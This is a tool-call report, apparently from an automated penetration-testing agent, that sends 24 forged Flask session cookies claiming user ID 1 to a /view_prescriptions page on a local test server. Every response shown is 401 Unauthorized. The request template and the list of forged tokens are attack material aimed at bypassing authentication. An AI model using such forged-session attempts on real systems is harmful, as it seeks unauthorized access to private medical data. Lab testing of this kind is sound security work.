# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MojOiGwMEG51536mlka3DrbTtI
- **Identifier**: test_forged_sessions_packet

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
include-code: 200,301,302
max-body-size: 4096
max-requests: 24
method: GET
packet: "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session={{params(t)}}\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: e119de6d-4522-4e12-b239-d605f5525aca
timeout: 10
variables:
    t:
        - eyJ1c2VySUQiOjF9.aw0lsQ.gqVXFcPiezi5hu-B28RPHFrotuI
        - eyJ1c2VySUQiOjF9.aw0lsQ.G49tXErGE594pQi0DhdMYHAwEOg
        - eyJ1c2VySUQiOjF9.aw0lsQ.CO6EnHfjncfRjm4FnGIllTOD0uI
        - eyJ1c2VySUQiOjF9.aw0lsQ.Gs019ZEdyPFqQV1iNi2kJig3lC8
        - eyJ1c2VySUQiOjF9.aw0lsQ.SyvA2ahet4ax20sDDRMXkTtV8OA
        - eyJ1c2VySUQiOjF9.aw0lsQ.13CGLrqnERNapf5ErzUhzYXE9Nc
        - eyJ1c2VySUQiOjF9.aw0lsQ.fj-Tu8SJgI4Blza2GWVwahidTnY
        - eyJ1c2VySUQiOjF9.aw0lsQ.SMR-_at-Uez2Ruq8Txb4g-lXZu8
        - eyJ1c2VySUQiOjF9.aw0lsQ.JFv9tE6kvxOnvTFmPn_WGh33DXE
        - eyJ1c2VySUQiOjF9.aw0lsQ.acFOjc1v3TdZ2Ke_gXIr3vbQXCg
        - eyJ1c2VySUQiOjF9.aw0lsQ.hJoArBru2XNi79AMzAe6ipL3y2A
        - eyJ1c2VySUQiOjF9.aw0lsQ.MHKTY6Rmr6tsvAzDDuNJ6AGVhB4
        - eyJ1c2VySUQiOjF9.aw0lsQ.BBPCTG5YtI6WrK8Wm68cXZnsSfY
        - eyJ1c2VySUQiOjF9.aw0lsQ.WLdlKnRDF8_7fGDXBvP2tCvvVRY
        - eyJ1c2VySUQiOjF9.aw0lsQ.gB7UXHOB3W-_b_LgnYl61aCAiPI
        - eyJ1c2VySUQiOjF9.aw0lsQ.SLdpAqB3mXECkdZZsQKyJzKIfcY
        - eyJ1c2VySUQiOjF9.aw0lsQ.YfPLNnvqm3RMl70HGPJMdqmWPGs
        - eyJ1c2VySUQiOjF9.aw0lsQ.IQjsNPkwZcyshB8BeRmYQqNYFLA
        - eyJ1c2VySUQiOjF9.aw0lsQ.mzM_MMRQMuMLrQ8b3McEnqB-a-s
        - eyJ1c2VySUQiOjF9.aw0lsQ.rytNfPT8KyKjMOaO3vDFXPTbbDU
        - eyJ1c2VySUQiOjF9.aw0lsQ.Uem4PNnkYIIN6ArIF69_ZPmVQGg
        - eyJ1c2VySUQiOjF9.aw0lsQ.k_eOHjVJzZLEc5MJ26Q0vMnIsIc
        - eyJ1c2VySUQiOjF9.aw0lsQ.g9mCLJ6KncXcRRKjvFMm2bcWe5c
        - eyJ1c2VySUQiOjF9.aw0lsQ.gyIlZVLa1u1hwqH8xQBL67Zijy4
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 24,
  "items": [
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 55,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.gqVXFcPiezi5hu-B28RPHFrotuI\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3003779881.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 46,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.G49tXErGE594pQi0DhdMYHAwEOg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2642784649.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 38,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.CO6EnHfjncfRjm4FnGIllTOD0uI\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3085036298.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 50,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.Gs019ZEdyPFqQV1iNi2kJig3lC8\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3839631095.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 29,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.SyvA2ahet4ax20sDDRMXkTtV8OA\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3072541792.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 24,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.13CGLrqnERNapf5ErzUhzYXE9Nc\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1858685748.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 24,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.fj-Tu8SJgI4Blza2GWVwahidTnY\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2419787419.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 20,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.SMR-_at-Uez2Ruq8Txb4g-lXZu8\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3905621457.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 20,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 9,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.JFv9tE6kvxOnvTFmPn_WGh33DXE\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2204825504.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1

... [truncated 8058 tokens, 64801 bytes and 892 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.mzM_MMRQMuMLrQ8b3McEnqB-a-s\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-322480439.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 31,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 20,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.rytNfPT8KyKjMOaO3vDFXPTbbDU\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3984517042.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 515,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/view_prescriptions"
    },
    {
      "artifact_error": null,
      "body_size": 317,
      "duration_ms": 35,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 21,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/view_prescriptions",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /view_prescriptions HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0\r\nCookie: session=eyJ1c2VySUQiOjF9.aw0lsQ.Uem4PNnkYIIN6ArIF69_ZPmVQGg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:29:43 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 317\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e401 Unauthorized\u003c/title\u003e\n\u003ch1\u003eUnauthorized\u003c/h1\u003e\n\u003cp\u003eThe server could not verify that you are authorized to access the URL requested. You either supplied the wrong credentials (e.g. a bad password), or your browser doesn\u0026#39;t understand how to supply the credentials required.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2673440787.txt",
